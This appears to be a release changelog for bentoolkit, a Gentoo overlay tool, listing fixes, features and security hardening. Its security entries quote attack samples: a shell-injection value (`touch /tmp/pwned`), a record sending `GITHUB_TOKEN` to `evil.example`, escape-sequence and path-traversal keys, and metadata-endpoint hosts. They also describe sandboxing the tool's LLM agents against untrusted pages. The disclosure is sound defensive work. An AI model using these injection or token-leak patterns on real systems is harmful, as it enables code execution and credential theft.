  (the tag's `go mod vendor`), an SPDX SBOM, SHA256SUMS and a cosign bundle
  for the tarball and the SBOM; `make release-deps-verify` regenerates the
  tarball byte for byte and checks the rest. The overlay ebuilds fetch the
  tarball, so they no longer need network access to build. See "Release
  assets" in docs/development.md.

### Fixed

- **`overlay autoupdate --check` no longer hangs when a package check
  misbehaves.** A check that returned neither a result nor an error crashed
  the worker while it held the run's lock, and the crash recovery waited on
  that same lock forever. The package is now reported as failed ("check
  returned no result") and the remaining packages are still checked.

- **A malformed JSON path in `packages.toml` is refused when the registry
  loads.** `path`, `commit_sha_path` and `versions_path` used to accept
  `a..b`, `a[0]b`, `a[+1]` or a stray `]` and then read something other than
  what was written (`a..b` read as `a.b`). They now follow one grammar, shared
  by the loader, `overlay autoupdate --lint` and the fetch itself, and the error
  names the package, the field and the quoted path. A `versions_path` whose
  `[*]` is followed by a name with no `.` (`[*]tag`) is now refused too; write
  `[*].tag`. No record of the bentoo overlay is affected.

- **`overlay autoupdate --lint` reads what the registry says.** A
  `track = "commit"` with a trailing comment, or with `base_from = ""`, now gets
  the legacy-base finding; a `type` followed by a comment is read; a
  non-boolean `binary` is named as such instead of "it says nothing"; and a
  mirror that repeats `url` or another mirror up to host case or a trailing `/`
  is refused at load.

- **`overlay compare` logs say what happened, once.** `Repository not found.`
  now carries the resolution error, and `Registry unavailable` carries the
  registry's load error when there is one. An unreadable secrets file is
  warned about once per `overlay compare`, `overlay autoupdate` or
  `overlay prune` run, naming the file, instead of once per repository and
  once more per update check. An interrupted comparison is logged as an
  interruption, not as `comparing packages: failed`.

- **The local VM gate prints a failing host job's real result.** A host job
  (gitleaks, osv-scanner, zizmor, the changelog check) that exited non-zero
  was killed by `set -e` before it recorded its exit code, so the verdict
  read "did not finish". It now reads `FAIL` with the job's duration, and the
  job's exit code is recorded in its `host-<name>.rc` file under the gate's
  log directory.

## [0.34.0] - 2026-10-09

### Added

- **A `LICENSE` file.** The README has always said MIT, but the repository
  shipped no license text, so GitHub reported the project as unlicensed and
  the code was, strictly, all rights reserved. The MIT text is now at the
  root.

- **A local CI gate, `scripts/ci-vm-gate.sh`.** It reproduces every CI job
  on a clean checkout of a commit: the Go jobs in a KVM guest (Ubuntu 24.04,
  as the hosted runner, non-root) and the scanners on the host. One PASS/FAIL
  line per job, logs kept. `scripts/ci-vm-create.sh` creates the guest from a
  cloud image without root. See docs/development.md.

### Changed

- **Building bentoolkit needs Go 1.27.** `go.mod` declares `go 1.27.0` and
  pins `toolchain go1.27.2`, which carries the standard-library fixes open
  against go1.27.1 (GO-2026-6599 to GO-2026-6617). Go 1.26 is no longer a
  supported build toolchain. The bentoo overlay already builds with
  `>=dev-lang/go-1.27.2`.

- **The lint pin moved from golangci-lint v2.13.2 to v2.14.0.** v2.13.2
  cannot read the export data of the Go 1.27 standard library ("export data
  version 5 is greater than maximum supported version 4"), so the Lint job
  failed on every commit since the move to Go 1.27. v2.14.0 reports no
  issue on the current tree, with and without the `chromedp` tag.

- **CI runs locally; GitHub runs only what cannot.** `.github/workflows/ci.yml`
  no longer starts on push or pull request. Every one of its jobs runs in the
  local gate (`scripts/ci-vm-gate.sh`), whose result is what a pull request
  rests on. The workflow stays as the definition the gate mirrors and as a
  kill switch (manual runs, or restore its triggers). CodeQL runs in the gate
  too, so the repository's CodeQL default setup is switched off.

- **YAML comes from `go.yaml.in/yaml/v3`, not `gopkg.in/yaml.v3`.** The old
  module was archived upstream on 2025-04-01 and will receive no further
  fixes; `go.yaml.in/yaml/v3` is its maintained continuation, with the same
  API. Output is unchanged: the notices feed's golden files pass untouched. A
  `depguard` rule keeps the old import from coming back.

### Fixed

- **The `claude` LLM provider works again with no `model` set.** Its default
  was `claude-3-haiku-20240307`, which Anthropic retired on 2026-04-19, so
  every request that relied on the default has failed since. The default is
  now `claude-haiku-4-5`. A config that names the retired model must change
  it the same way.

- **`overlay autoupdate --apply` no longer makes the package's other versions
  lose their Manifest entries.** Promotion wrote the candidate's Manifest,
  which covers only the new version, over the published one, so every other
  ebuild of the package was left with no DIST entry and could not be
  installed (seen on `dev-util/flutter`). The other versions keep their DIST
  entries now: the published records stay, the candidate's are added, and a
  record for the same file is taken from the candidate.

- **`config.example.yaml` documents every key, in English.** It was the one
  Portuguese file in the repository and it never mentioned
  `autoupdate.distdir`, `autoupdate.distfiles_cache` or any of the
  `autoupdate.validate` block. All three are now there, commented out with
  their defaults. A new test fails when the code reads a key the example
  does not mention, the direction the existing strict-decode test could not
  see.

- **`docs/development.md` describes the project as it is.** Its tree listed
  eight files and a `logger/` package that no longer exist and left out the
  tray, snapshot, notice and desktop packages. It now maps every package and
  every `make` check, and it no longer tells you to `go install`
  govulncheck, which `go.mod` already provides as a tool.

- **`bentoo completion --help` gives Linux instructions.** The macOS/Homebrew
  line is gone, and the bash example writes to the per-user
  bash-completion directory instead of `/etc`, which needs root.

- **Refreshing a cloned repository works with git 2.43.** When `git pull
  --ff-only` fails, the git-clone provider falls back to a fetch and a
  `git reset --hard` to the fetched branch. That reset was written as
  `git reset --hard --end-of-options origin/<branch>`, which git 2.43 (the
  version Ubuntu 24.04 ships) rejects, so on such a system the fallback
  always failed. It is now `git reset --hard origin/<branch> --`: the ref
  still cannot be read as an option, since it always begins with `origin/`,
  and the trailing `--` keeps it from being read as a path.

## [0.33.3] - 2026-10-08

### Security

- **Built with Go 1.26.9 and `golang.org/x/net` v0.60.0** (GO-2026-6617,
  CVE-2026-97032: an HTTP/2 server crash from a race in the HPACK encoder of
  `net/http`). bentoolkit and `bentoo-tray` only act as HTTP clients, so the
  crash path is a server one, but `govulncheck` reaches the affected
  `net/http` code from the HTTP client paths and the toolchain in `go.mod`
  decides what a release links against. Both fixes were taken on the day
  they were published, ahead of the usual seven-day wait for new
  dependencies, because they are the Go team's own security releases.

### Fixed

- **`bentoo-tray` stopped while starting exits 0.** A SIGINT, SIGTERM or
  SIGHUP that reached the tray while it was starting made it log
  `bentoo-tray could not start` and exit `1` — also at the moment the session
  bus had already granted it its name but not yet answered, which made the
  tray's signal test fail intermittently. The name request now runs to its
  answer (bounded by 2 s), and a stop signal during startup stops the tray
  cleanly: the state is saved, the name released, and the exit code is `0`
  with an INFO line. The tray's version is 0.1.1.

## [0.33.2] - 2026-10-08

### Fixed

- **The LLM manifest repair reuses what the first attempt downloaded.** When
  the manifest step of a staged `overlay autoupdate --apply` failed, the
  repair started from an empty distdir and the first attempt's downloads were
  deleted, so every distfile was fetched again: a host that went down in
  between (download.documentfoundation.org on 2026-10-02) failed the repair
  too, and a large package paid the download twice. The first attempt's
  completed files now move into the repair's distdir; partial downloads
  (`.__download__`) and links into the distfiles cache are left behind.

- **A staged apply reuses distfiles already in the distfiles cache.** The
  staged tree holds the candidate ebuild alone, so a staged
  `overlay autoupdate --apply` could not name the distfiles the new version
  needs and downloaded them again even when the distfiles cache or the host
  DISTDIR already had them. The names now come from the published package's
  Manifest and ebuilds: the manifest step links the cached files in, and the
  LLM manifest repair receives copies of them (copies, never links, since
  the repair's agent can write to its directory).

## [0.33.1] - 2026-10-06

### Changed

- **`bentoo-tray` has its own version, starting at 0.1.0.** It printed
  bentoolkit's release under the wrong name (`bentoo version 0.33.0`); its
  version now lives in `internal/tray/version/VERSION`, embedded at build
  time, and moves only when the tray changes. `bentoo-tray --version` reads
  `bentoo-tray version 0.1.0`, with the bentoolkit release it was built from
  on the next line (`bentoolkit: 0.33.1`). The startup log line gains a
  `bentoolkit` attribute beside `version`, and the feed request's User-Agent
  is `bentoo-tray/0.1.0`. `bentoo --version` is unchanged.

## [0.33.0] - 2026-10-06

### Added

- **A JSON log file, and `BENTOO_LOG_LEVEL`.** Every run appends its
  diagnostics to `$XDG_STATE_HOME/bentoo/logs/bentoo.log`
  (`~/.local/state/bentoo/logs/bentoo.log` by default), one JSON object per
  line, at `info` and above whatever `--quiet` says. `BENTOO_LOG_LEVEL`
  (`debug`, `info`, `warn`, `error`) sets the stderr level when neither
  `--verbose` nor `--quiet` is given.

- **`make build` is reproducible, and `make checksums` writes `SHA256SUMS`.**
  The build date stamped into the binaries was the wall clock, and the
  checkout's path was embedded, so two builds of one commit never matched.
  The date now comes from `SOURCE_DATE_EPOCH`, else the last commit, and every
  build uses `-trimpath`. `make checksums` records the SHA-256 of the binaries
  in `build/`.

- **`requires` in `packages.toml`: packages that must move together.** A
  record can declare that its ebuild pins another package at a version
  upstream publishes beside its own — dev-lang/flutter pins
  `~dev-lang/dart-<dart_sdk_version>`, and four flutter bumps shipped with the
  previous pin. `--check` captures the required version from the same release
  object and reports whether it is `present`, `pending` or `missing`.
  `--apply` rewrites the pinned atom, and waits (keeping the pending entry)
  while neither the overlay nor ::gentoo holds that version. `--apply all`
  applies the required bump first. The JSON check report gains a
  `requirements` key on every package (empty when none).

- **A bump warns about `files/` named for the old version.** A patch named
  with the old `${P}` made the new ebuild die in `src_prepare`. When the ebuild
  builds `${FILESDIR}` paths from a version variable and such a file exists,
  `--check` and `--apply` now name it and the name the new ebuild will look
  for. They warn rather than rename, because the previous ebuild may still
  read the old name.

- **`--apply` regenerates the bumped package's md5-cache.** A bump left the
  previous version's `metadata/md5-cache` entry behind and wrote none for the
  new one, and the overlay once held 548 orphaned entries. After a successful
  apply, `egencache` now runs for that package against the checkout, which also
  removes the entries of versions `--clean` deleted. A failure is a warning and
  keeps the bump.

- **`--overlay <path>`, and the current checkout is used.** Every command took
  the overlay from `overlay.path` alone, so `--lint` in a worktree reported
  green on the main checkout it actually read. `--overlay` now chooses the
  overlay for one run. Without it, a run started inside another checkout of
  the same overlay (same `profiles/repo_name`) uses that checkout and logs
  that it did.

- **`aux_url` in `packages.toml`.** `aux_pattern` can read `aux_var`'s value
  from a URL other than the version page: jdtls's build id in `latest.txt`,
  codex's `RUSTY_V8_TAG` in the release's `Cargo.lock`, a TypeScript pin in a
  `package.json`. `{version}` in it is replaced by the detected version and is
  accepted only in the path or query, so an upstream value cannot choose the
  host. Credential headers are not sent there.

- **`mirrors` in `packages.toml`.** A record can list URLs that serve the same
  content as `url`. When `url` fails, each mirror is probed in order with the
  whole record, `script` records included, before `fallback_url`. Credential
  headers stay with `url`. A check fails as a network failure only when every
  source failed in transport; if `url` answered with something the record
  cannot read, the record is still blamed and the registry repair is offered.

- **A bump warns when ::gentoo ships the version it leaves behind, and its
  copy differs.** A bump copies our own ebuild forward and never reads
  ::gentoo, so every fix the distribution made to that revision was dropped in
  silence — a parity audit of the overlay traced 40 findings to it (mesa's
  `RUST_MIN_VER`, modemmanager's gobject-introspection floor). `--check` and
  `--apply` now print a stage line naming both files when ::gentoo ships the
  exact version being left behind and the two differ. It never blocks or
  changes the bump, and stays silent when ::gentoo lacks that version or the
  copies are identical. The tree is `/var/db/repos/gentoo`; `BENTOO_GENTOO_REPO`
  overrides it, and an empty value switches the check off.

- **`bentoo-tray`, a desktop notifier for the overlay's notices.** A new
  binary reads the notices feed (`https://obentoo.org/notices.json`, JSON Feed
  1.1 with ETag revalidation, a 1 MiB cap and backoff) and the unread bentoo
  news items, keeps the notices that concern packages installed from the
  bentoo repository, and shows them as desktop notifications (Open, Mark as
  read) and a StatusNotifierItem tray icon with a menu (Check now, Mark all as
  read, Pause, Quit). Security notices cannot be muted; a first run notifies
  only applicable security notices. It honours metered and offline
  connections through NetworkManager, opens notice pages through the desktop
  portal (never bypassing a portal that an administrator locked down),
  logs key=value lines at `BENTOO_TRAY_LOG_LEVEL`, and keeps its state
  in `$XDG_STATE_HOME/bentoo-notices/state.json` — including when the next
  check may run, so a restart honours the server's `Retry-After` and the
  backoff. Notification titles are sent as plain text, and the body is
  escaped only for a notification server that renders markup. `make install` adds its
  desktop entry, a systemd user unit and its icons; configure it in the new
  `tray:` config section. On GNOME the icon needs
  `gnome-shell-extension-appindicator`.

### Changed

- **Diagnostics on stderr are `key=value` lines, and secrets are redacted
  from them.** bentoo's warnings and errors now go through `log/slog`: each is
  one line such as `level=WARN msg="loading config: failed" err="..."`, with
  the variable data in attributes instead of inside the sentence. A failing
  command's cause reads `level=ERROR msg="command failed" err="..."`. Every
  secret bentoo resolved, and the value of any credential-named attribute, is
  written as `***`. Command results, reports and prompts keep their shape.

- **New dependency: `github.com/godbus/dbus/v5` v5.2.2.** The `bentoo-tray`
  desktop notifier speaks D-Bus (StatusNotifierItem, dbusmenu, Notifications,
  the OpenURI portal and NetworkManager); the standard library has no D-Bus
  client, and godbus is pure Go, so the binaries stay `CGO_ENABLED=0`.
  v5.2.2 was published on 2025-12-29.

- **The README is a front page; the reference moved to `docs/`.** Installation,
  build and test stay in `README.md`; configuration, every command family,
  runtime behaviour (exit codes, timeouts, headers), snapshots, the tray and
  development notes now live in `docs/configuration.md`, `docs/overlay.md`,
  `docs/distfiles.md`, `docs/notices.md`, `docs/autoupdate.md`,
  `docs/behaviour.md`, `docs/snapshot.md`, `docs/tray.md` and
  `docs/development.md`, moved unrewritten. Releases 0.1.0 to 0.29.1 moved to
  `docs/changelog/0.1.0-0.29.1.md`, also unrewritten.

- **Messages and flag help no longer cite internal tracker IDs.** A handful of
  operator-visible strings ended in references such as `(R9.6)` or `(S042-D7)`
  that pointed at planning notes outside the repository; the reference is gone
  and the rest of the sentence is kept. The `overlay validate` export note says
  "A later change" where it named a planning story. The `llm_prompt` warning
  now points at `docs/autoupdate.md` instead of the README. Source comments
  were cleaned the same way and shortened to the contract and its reason, and
  the new `make audit-comments` target, run by `make audit` and the CI lint
  job, fails on a tracker ID or a comment block of 20+ lines in non-test Go
  code.

### Removed

- **The playwright-go backend of the `script` parser, and its `playwright`
  build tag.** Two backends did one job; chromedp stays, because it drives the
  system Chrome with no Node.js driver and no `playwright install` step, and it
  is already the overlay ebuild's default (`USE=browser`). Build with
  `-tags chromedp` and keep a Chrome or Chromium executable on `PATH`. A build
  that still passes `-tags playwright` now fails to compile with a message
  naming `-tags chromedp`, so no binary ships silently without browser
  support; an ebuild using `USE=playwright` must move to `USE=browser`. The
  backend is now chosen by build constraints alone, and a binary built without
  the tag reports that it needs `-tags chromedp` and Chrome or Chromium.
  `github.com/mxschmitt/playwright-go` and its three indirect modules leave
  `go.mod`.

### Fixed

- **`overlay compare` and `overlay prune` stop on the first `Ctrl+C`.** The
  repository registry download ignored the interruption, so while
  api.gentoo.org never answered both commands ran on for 30 s (compare up to
  60 s: a second download for its hint), then reported "repository 'gentoo'
  not found". They now exit `1` at once and print `interrupted while fetching
  the repository registry`. `overlay autoupdate --revive`, `--revive-list` and
  `--check --revivable` share the fix.

- **`--check` caps requests per host, and script records share a
  navigation.** `--concurrency` bounded packages, not connections, so a host
  that stopped answering could hold as many hung requests as the run had
  workers. At most 6 are now in flight per host. Records running the same
  `script` on the same `url` (libreoffice and libreoffice-l10n) each opened
  their own browser; they now share one evaluation per run.

- **The autoupdate state follows `XDG_CONFIG_HOME`.** `config.yaml` honoured
  it, but `pending.json` and the version cache were hard-coded under
  `~/.config`. A run with a temporary `XDG_CONFIG_HOME` therefore read a
  scratch overlay and still wrote into the real pending list.

- **`--check <pkg>` and `--apply` honour `hold` and `enabled = false`.** Only
  the full scan skipped them: an explicit check fetched a held or disabled
  package and queued its update, and the applier refused held packages but
  applied disabled ones. A single check now reports the package as skipped
  without fetching it, and the applier refuses both, keeping the pending entry.

- **`series` is matched against the PV, not the revision.** An exact series
  such as `^1\.8\.3$` rejected the line's own `1.8.3-r1`, so every revbump
  broke the entry. Existing `(?:-r[0-9]+)?$` workarounds keep matching.

- **A bump fails when its Manifest misses a DIST entry.** `pkgdev manifest`
  exiting 0 did not prove every `SRC_URI` file was digested, and a batch bump
  once shipped 76 ebuilds that could not fetch. After the manifest step,
  `pkgcheck scan -k MissingManifest` now checks the new version, and a missing
  distfile fails the apply. When pkgcheck is absent or fails, the apply goes
  on and a warning says the check did not run.

- **`fallback_url` probes like the primary source.** The fallback kept only
  the parser fields, so it lost the record's `timeout`, its custom
  `User-Agent` and its `series`/`suffix`. With `select = max`, that let the
  fallback return a version outside the series and fail the whole check.
  The fallback now keeps `timeout`, `series`, `suffix`, `suffix_when` and
  every header except the credential-bearing ones (`Authorization`,
  `X-Api-Key`, `X-Auth-Token`, `Private-Token`), which stay with the primary
  host.

- **A network failure no longer offers "Fix registry?".** Timeouts, TLS EOF,
  exhausted retries and an open circuit breaker now also wrap the new
  `ErrUpstreamUnreachable`, and the interactive LLM repair skips them, so a
  distracted "y" cannot rewrite a record that was correct. A host that does
  not resolve is still offered, since that is usually a mistyped `url`.

- **Ctrl-C now stops `overlay autoupdate --apply all` and in-flight network
  calls.** A cancelled `--apply all` used to keep dispatching every queued
  package, each one copying and rewriting an ebuild before it failed and rolled
  back; it now starts no package after the cancel and reports each package it
  never began as a failure, so the exit status stays non-zero. The Claude API,
  OpenAI and Ollama requests, the GitHub rate-limit lookup and the host
  `portageq distdir` query now end within seconds of a cancel instead of running
  to their own timeouts. `overlay analyze` now applies its 60 s LLM timeout,
  which caps a slow local Ollama model below Ollama's own 120 s.

## [0.32.0] - 2026-10-01

### Security

- **BREAKING: an authenticated fetch only sends `BENTOO_FETCH_*` variables.**
  A `packages.toml` record's `fetch_serial_env` and `fetch_form_env` could name
  any variable — `GITHUB_TOKEN`, an LLM key, a `BENTOO_REPO_<NAME>_TOKEN` — and
  the value was resolved through the secrets chain and posted to the record's
  own `fetch_url`, which the record's author chooses. A name that does not begin
  with `BENTOO_FETCH_` now refuses the record before anything is resolved, in
  the sweep, in `bentoo distfile` and in `overlay autoupdate --lint`, with the
  same message naming the variable, the key and its replacement; the rest of a
  sweep still runs. `--lint` now runs the authenticated-fetch parser, so it also
  reports the records the fetch would refuse for other reasons. `BENTOO_FETCH_*`
  variables are also never expanded in a header: they stay literal with a
  `Warn`. **Migration:** rename each variable `X` to `BENTOO_FETCH_X` in the
  record and in the environment or secrets file.
- **The `BENTOO_FETCH_` refusals print the record's variable names quoted.**
  A `fetch_form_env` name is URL-decoded, so `%0A` or `%1B` put a raw newline
  or escape sequence into `--lint`, the sweep report and `bentoo distfile`
  output — enough to forge a report line or drive the terminal. The name and
  its suggested `BENTOO_FETCH_` replacement are now quoted and escaped in both
  the `fetch_serial_env` and the `fetch_form_env` refusal.
- **An authenticated-fetch variable name may use only letters, digits and
  underscore.** A name such as `BENTOO_FETCH_X%0Aforged` passed the prefix rule
  and, being unset, reached the missing-secret error with its newline or escape
  sequence raw. `fetch_serial_env` and every `fetch_form_env` variable outside
  `BENTOO_FETCH_[A-Za-z0-9_]+` now refuse the record before anything is
  resolved, in the sweep, `bentoo distfile` and `--lint`; the missing-secret
  error and the unknown `fetch_*` key error print what they name quoted.
  **Migration:** a name such as `BENTOO_FETCH_A-B`, resolvable only from the
  secrets file, must be renamed (e.g. `BENTOO_FETCH_A_B`) in the record and
  in the secrets file.
- **`overlay autoupdate --list` escapes what it prints from the pending
  list.** It reads the pending-updates file without loading `packages.toml`,
  so the key check above never sees it: an apply error carries text from
  outside, and an entry recorded before that check may carry a hostile key.
  Each field — package, versions, status, error — is now printed quoted when
  it holds a non-printable character, so it can no longer drive the terminal
  or forge a line; printable entries print exactly as before.
- **A `packages.toml` key holding a non-printable character refuses the
  load.** A quoted TOML key can hold an escape sequence, a newline or a
  bidirectional format character (`["cat/x\u001b[2J"]`), and the key is printed
  raw by every message that names a record. Such a key now stops the file from
  loading, with an error naming it quoted, so it can no longer drive the
  terminal or forge lines in `--lint`, sweep, check, apply or `bentoo distfile`
  output; `--lint`'s text scan, which runs before the parser, prints it
  quoted too.
- **A `packages.toml` key can no longer name a directory outside its
  category.** A key whose category or package half is `.`, `..`, or holds a
  `/`, `\` or NUL byte (`../x`, `cat/..`) used to be joined under the overlay
  as-is; it is now refused as an invalid package key, naming the half that was
  refused. No real Gentoo atom has that shape.
- **`fetch_url` and `fetch_id_url` must be absolute `http(s)` URLs with a fixed
  host.** A `file:`, `ftp:` or relative template, or one with `{id}` or
  `{version}` in the host, is refused by the download and by `--lint`, so a
  catalogue id or an upstream version can no longer choose which host receives
  the request. Placeholders in the path or query still work.

- **Every `claude` agent bentoo spawns now receives an allow-listed environment,
  not bentoo's whole one.** The text client, the manifest, registry and build
  fixers and the bump reviewer used to inherit every variable bentoo had —
  `GITHUB_TOKEN`, the ntfy token, the SMTP password, every `BENTOO_*` value — in
  a process that reads untrusted upstream pages. The child now gets only `PATH`,
  `HOME`, `TMPDIR`, `LANG`, `TERM`, `CLAUDE_CONFIG_DIR`, the CA and proxy
  variables, and the `LC_*` and `XDG_*` families; the manifest fixer also gets
  `PORTAGE_*` and exactly one `DISTDIR`, the one the applier computed. In bare
  mode the resolved API key is the only `ANTHROPIC_API_KEY` entry, so a key the
  caller's shell exports can no longer sit beside it as a duplicate (this is
  also why `TestChildEnv_InjectsResolvedKey` failed inside a Claude Code
  session). `ANTHROPIC_BASE_URL` and the Bedrock/Vertex switches are not on the
  list, so those setups lose the agents until a later change adds them.

- **One builder now writes every `claude` agent's permission arguments.** Each
  rule is its own argv element; `Read` and `Edit` are scoped to the agent's own
  directory as `Read(//<dir>/**)` and `Edit(//<dir>/**)` (writes are scoped
  through `Edit`, the only rule the CLI consults for them); the secrets files
  are denied by path; WebFetch is granted only as `WebFetch(domain:<host>)` for
  hosts that are lowercase DNS names — a host from `packages.toml` or `pkgdev`
  output that is not one is dropped with a warning, so it cannot widen or forge
  a rule. Every agent runs with `--permission-mode dontAsk`, no user, project or
  local settings, no MCP servers or account connectors, and inline settings that
  block reads outside its working directories and refuse `bypassPermissions`.
  A directory outside `[A-Za-z0-9._+@/-]` (for example an overlay path with a
  space) now stops the fixer before it spawns, with an error naming the path.

- **An IPv4 literal never becomes a WebFetch host.** A host whose last label is
  a number — `127.0.0.1`, `10.0.0.1`, `169.254.169.254`, and the spellings a
  WHATWG URL parser also reads as an address, such as `127.1` and
  `127.0.0.0x1` — is dropped with a warning, like any other host that is not a
  DNS name. The manifest fixer takes hosts from the URLs `pkgdev` prints, which
  upstream controls, and a literal there would grant a fetch straight to
  loopback, the internal network or a cloud metadata endpoint. This judges the
  host's spelling, not its resolution: a DNS name that resolves to such an
  address (for example `169.254.169.254.nip.io`) is still granted, and only
  egress rules for the agent's user close that — see `SECURITY.md`.

- **Every agent now runs under those scoped permissions.** The manifest fixer
  keeps `Read`, `Edit`, `Write`, `Bash(pkgdev *)` and WebFetch — its WebFetch
  reaches the hosts of the package's `url`/`fallback_url` and the http(s) URLs
  `pkgdev` printed, plus GitHub; `Bash(wget *)`, `Bash(cat *)` and
  `Bash(ls *)` are gone. The registry fixer keeps `Read`, `Edit`, `Write` and
  WebFetch to its entry's own hosts; `Bash(curl *)` is gone. The build fixer's
  `Read`/`Edit` reach only the staged package directory. The text client (no
  tools at all) and the bump reviewer (`Read` only) now run in a private 0700
  directory created for each call and removed afterwards, instead of in
  bentoo's working directory, which a read-only tool could otherwise read.
- **BREAKING: a header credential now goes only to the hosts it belongs to.**
  `packages.toml` lives in the overlay repository, so any contributor could
  write a record pairing `url = "https://evil.example"` with
  `X-Api-Key = "${GITHUB_TOKEN}"`, and `bentoo overlay autoupdate --check`
  would send the maintainer's token there. Each expandable variable is now
  bound: `GITHUB_TOKEN` to the GitHub hosts over https, `GITLAB_TOKEN` to
  `https://gitlab.com`, `BENTOO_*` to the host of the package's own `url` or
  `base_url`. A record that breaks its binding fails its own check, before any
  request is sent, with a message naming the header, the variable and the
  host; the rest of the batch runs, and the refused package does not fall back
  to `fallback_url` or the LLM stage. **Migration:** move a credential that must
  reach another host into a `BENTOO_*` variable.
- **BREAKING: `OPENAI_API_KEY` and `ANTHROPIC_API_KEY` are no longer expanded in
  a header.** No upstream a package names has a reason to receive the
  maintainer's LLM keys. A reference is now passed through literally with a
  `Warn`. **Migration:** rename the variable to `BENTOO_*`
  (e.g. `${BENTOO_OPENAI_API_KEY}`).
- **A redirect no longer carries a credential to another host or to plain
  http.** Go forwards custom headers such as `X-Api-Key` and `Private-Token`
  to whatever host a redirect names; every client that can carry a credential
  now drops those headers once a redirect chain leaves the original host, and
  refuses an https-to-http redirect instead of sending the token in
  cleartext. An authenticated fetch whose form is redirected (307/308) to
  another host is refused rather than re-posting the serial there.
- **BREAKING: a GitLab repository must use https, and the automatic GitHub
  token is sent over https only.** An `http://` GitLab repository URL sent
  `PRIVATE-TOKEN` in cleartext; it is now rejected with a message saying https
  is required. A request to `http://api.github.com/` no longer receives the
  token.
- **BREAKING: bentoolkit's own secrets are never expanded in a header.**
  A `BENTOO_*` variable goes to the host of the record's own `url`, and the
  record's author picks that url, so a `packages.toml` PR naming
  `${BENTOO_NTFY_TOKEN}`, `${BENTOO_SMTP_PASSWORD}` or a
  `${BENTOO_REPO_<NAME>_TOKEN}` could have received the maintainer's
  notification, mail or repository token. Those references now stay literal
  with a `Warn`. **Migration:** give a header credential its own `BENTOO_*`
  name. A GitLab URL rejected for not using https is also shown without its
  userinfo or query, so a token written into it no longer reaches the log.

- **Autoupdate no longer writes a malformed upstream value into an ebuild.** An
  `aux_pattern` capture and an upstream commit hash used to reach the bash
  source of the new ebuild unchecked. A captured `x"; touch /tmp/pwned; "`
  closed the quoted assignment and left a shell command for `emerge` to run.
  Now an aux value outside `[A-Za-z0-9._+-]{1,128}` and a commit hash that is
  not 40 lowercase hex are refused before anything is staged:
  - Under `--apply`, the package is marked failed with the value named, its
    directory is left byte-identical, and an `--apply all` batch carries on
    with the others.
  - Under `--check`, the package is reported skipped with the value named, and
    no gate runs on it. The check stages the same ebuild and runs `pkgdev
    manifest` and the configure step on it, so it was a second way in.
  - The function every ebuild writer calls refuses the value as well, so a
    writer added later is covered without having to remember the check.
- **An accepted value is written literally.** The replacement template expanded
  `$1`/`${2}` inside the value itself, so `a${1}b` became `aMY_BUILD="b`. The
  value's `$` is now escaped before substitution.

- **A `snapshot.toml` value can no longer inject a directive into btrbk.conf
  or a systemd unit.** A newline in a value reached `btrbk.conf` or the timer
  unit as an extra directive, and a config path containing a space, `%` or `$`
  was split or expanded by systemd. A control character in any value those
  files use is now refused with an error naming it, and `ExecStart` arguments
  are quoted and escaped as systemd expects. Ordinary values render exactly as
  before.

- **A branch or path beginning with `-` can no longer be read as a git
  option.** `overlay add` stages a path after `--`, and merge, fast-forward and
  rebase pass the branch after `--end-of-options`, so such a name is taken as a
  file or a revision.

### Added

- **`bentoo notice new` and `bentoo notice revise` author a notice in both
  places it lives.** One command writes the overlay's GLEP 42 news item
  (`metadata/news/<id>/<id>.en.txt`) and, when the new `notice.site_path` key
  is set, the site's `src/content/notices/<id>.yaml`, with one shared ID.
  Everything portage or the site build would reject — type, severity, the ID's
  short name, title and summary lengths, `--affects` ranges, control
  characters, a future date — is refused before any file is written, and a
  failed second write removes the first. `revise` opens the current text in
  `$VISUAL`/`$EDITOR`, bumps the news item's `Revision` and the site file's
  `updated` together, and replaces both atomically. Neither command runs git:
  both print the paths written and the commands to review, commit and push.

- **`--format json` for `overlay compare` gains three keys.** Every package now
  has `cause` and `error`. Both are always present, both are `""` on a row that
  did not fail, and `error` holds the full text on one line. The run gains
  `reading_failures`, a list of `{"cause", "count"}` over the same comparisons
  `unread` counts. These keys are only added: `schema` stays `2`, and no
  existing key is renamed or removed.

### Fixed

- **`bentoo notice` no longer loses the text typed above the scissors line.**
  The editor's file ends its instructions with a scissors line, and only what
  was below it used to be kept — so a body typed at the top of the file, where
  most editors open, was discarded, `notice new` failed with an empty body and
  the temporary file went with the text. Text above the line is now kept; only
  the `#` instruction lines there are dropped, and everything below the line is
  still kept as written.

- **A Manifest `DIST` line named `.` or `..` is no longer read as a
  distfile.** Joined onto the distdir, such a name points at the distdir
  itself or its parent. Names that merely contain dots (`...`, `.foo`,
  `foo..tar.gz`) are still read.
- **An ebuild path whose category or package is `.` or `..` is refused.**
  `././x/x-1.ebuild` used to parse with category `.`, and the path it
  rendered back (`./x/x-1.ebuild`) did not parse at all.

- **One failing upstream no longer stalls every check.** The autoupdate HTTP
  client kept a single circuit breaker for all hosts, so two dead hosts made
  every other package fail with "circuit breaker open" for 30 s. Each
  upstream host:port now has its own breaker, and the refusal names the host
  that was refused.
- **Ctrl-C no longer waits out retries and lookups.** A retry wait now ends as
  soon as the check is cancelled or its deadline passes, and the error says
  "cancelled" or "deadline exceeded". `overlay compare`, `--list-revivable` and
  revive stop their in-flight GitHub and GitLab lookups instead of running into
  their 30 s timeouts. A git-clone lookup no longer starts once the command is
  cancelled, and a clone already in flight stops with it (it was, and still
  is, bounded at 2 minutes); updating an existing clone is not yet
  cancellable.
- **Retries are spread out and honour `Retry-After`.** The 1 s / 2 s / 4 s
  backoff is now the ceiling of a random wait, so many packages retrying one
  host no longer retry in lockstep. A 429 or 503 carrying `Retry-After` waits
  exactly that long; one asking for more than 60 s, or for longer than the
  check has left, fails at once with a message naming the host and the wait.
- **Provider and registry responses are bounded.** GitHub and GitLab API
  bodies and the repository-registry download are capped at 10 MiB, and the
  registry download gives up after 30 s and falls back to the eselect cache.
- **Error causes survive wrapping.** A failed check, retry exhaustion, a
  manifest or compile failure and an authenticated distfile fetch keep their
  underlying cause (cancellation, timeout, process exit) reachable, without
  changing their text; the authenticated fetch still never shows a credential.

- **`overlay rename` no longer overwrites one ebuild with another.** The rename
  strips the revision, so `foo-1.0.ebuild` and `foo-1.0-r1.ebuild` both mapped
  to `foo-1.1.ebuild`. Both were moved, the second on top of the first, and the
  run reported `Renamed 2 ebuild(s)`. The newer revision was silently lost, with
  or without `--force`. A shared target is now shown in the preview with every
  source, and the rename exits 1 before prompting and before moving anything,
  including under `--dry-run`. `--force` does not override this.
- **`overlay rename` refuses a new version that is not a version.** A value such
  as `1.2/../../../x` became part of the target path and moved the ebuild out of
  its package directory. It is now refused before the configuration is read, and
  the value is named.
